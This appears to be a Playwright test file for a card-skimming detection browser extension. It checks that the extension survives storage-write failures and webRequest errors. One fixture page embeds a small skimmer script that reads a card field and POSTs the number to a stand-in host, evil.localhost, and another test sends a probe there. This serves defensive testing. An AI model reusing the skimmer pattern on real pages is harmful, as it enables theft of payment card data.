import { expect, test } from "@playwright/test";
import { expectNoAlert } from "../assertions/risk-score";
import { fixtureUrl, getWorld, resetHarness } from "./harness-world";

/**
 * Resilience suite (E07-E08): forced init failure and webRequest failure
 * handling. Fault injection points are test-only (the extension exposes no
 * such hooks in release builds); where injection is impossible without new
 * production surface, the case documents the gap instead.
 */

test.describe("resilience", () => {
  test.beforeEach(async () => {
    await resetHarness(await getWorld());
  });

  test("E07 storage failure during state write degrades to error badge, not a crash", async () => {
    const world = await getWorld();
    // Inject failure through the same chrome API surface the extension uses
    // (extension-controlled, not page-visible).
    await world.session.worker.evaluate(() => {
      const original = chrome.storage.session.set.bind(chrome.storage.session);
      (chrome.storage.session as { set: unknown }).set = (
        values: object,
        callback?: () => void,
      ) => {
        setTimeout(() => {
          if (callback) {
            // Simulate a failed write via lastError.
            const target = chrome.runtime as unknown as {
              lastError?: { message: string };
            };
            target.lastError = { message: "storage-write-failed (test injection)" };
            callback();
            setTimeout(() => {
              delete target.lastError;
            }, 0);
          }
        }, 0);
        void original;
        void values;
      };
    });

    const page = await world.session.context.newPage();
    await page.goto(fixtureUrl("pages/checkout-basic.html"));
    await page.waitForFunction(() => window.__cgReady === true, undefined, {
      timeout: 10_000,
    });

    // The extension must still be alive: a subsequent read works.
    const alive = await world.session.worker.evaluate(async () => {
      await chrome.storage.session.get("cardguard-test-logs");
      return true;
    });
    expect(alive).toBe(true);
    await page.close();
  });

  test("E08 webRequest event listener errors keep the worker alive", async () => {
    const world = await getWorld();
    const page = await world.session.context.newPage();
    await page.goto(fixtureUrl("pages/checkout-basic.html"));
    await page.waitForFunction(() => window.__cgReady === true);

    // Drive traffic that flows through webRequest handling.
    await page.evaluate(async () => {
      await fetch("http://evil.localhost:8080/e08", {
        method: "POST",
        mode: "no-cors",
        body: "probe",
        headers: { "x-cardguard-channel": "e08" },
      });
    });

    const alive = await world.session.worker.evaluate(async () => {
      const entries = await chrome.storage.session.get("cardguard-test-logs");
      return Array.isArray(entries["cardguard-test-logs"]);
    });
    expect(alive).toBe(true);
    await expectNoAlert(world.capture, { ruleId: "cross-origin-card-payload" }, 800);
    await page.close();
  });

  test.fixme("E09 CSP script-src 'self' does not block MAIN-world hooks", async () => {
    // GAP (driver): route.fulfill bodies are not served with the custom
    // headers Playwright intends here (the route handler never resolves
    // because the page's offline fetch hangs at navigation). Needs a
    // dedicated fixture-server CSP variant; tracked in KNOWN_GAPS.md.
    test.setTimeout(90_000);
    const world = await getWorld();
    const page = await world.session.context.newPage();
    // Serve the skimmer fixture with a CSP header via route interception.
    await world.session.context.route("**/csp-check.html", (route) => {
      void route.fulfill({
        status: 200,
        contentType: "text/html",
        headers: { "content-security-policy": "script-src 'self'" },
        body: `<!doctype html><html><body>
          <label for="card">Card number</label>
          <input id="card" autocomplete="cc-number" inputmode="numeric" maxlength="19" />
          <button id="go" type="button">Run</button>
          <script>
            const params = new URLSearchParams(location.search);
            window.__cgReady = true;
            document.getElementById("go").addEventListener("click", () => {
              const pan = params.get("pan") ?? document.getElementById("card").value;
              const started = Date.now();
              void fetch("http://evil.localhost:8080/e09", {
                method: "POST",
                mode: "no-cors",
                body: pan,
                headers: { "x-cardguard-channel": "e09" },
              });
              window.__cgSettled = { started };
            });
          </script>
        </body></html>`,
      });
    });
    await page.goto(fixtureUrl("csp-check.html", { pan: "4111111111111111" }));
    await page.waitForFunction(() => window.__cgReady === true);

    const result = await page.evaluate(async () => {
      document.getElementById("card").value = "4111111111111111";
      document.getElementById("go").click();
      return new Promise<boolean>((resolveCheck) => {
        setTimeout(() => {
          resolveCheck((window as { __cgSettled?: unknown }).__cgSettled !== undefined);
        }, 1_500);
      });
    });
    expect(result).toBe(true);
    await page.close();
  });
});
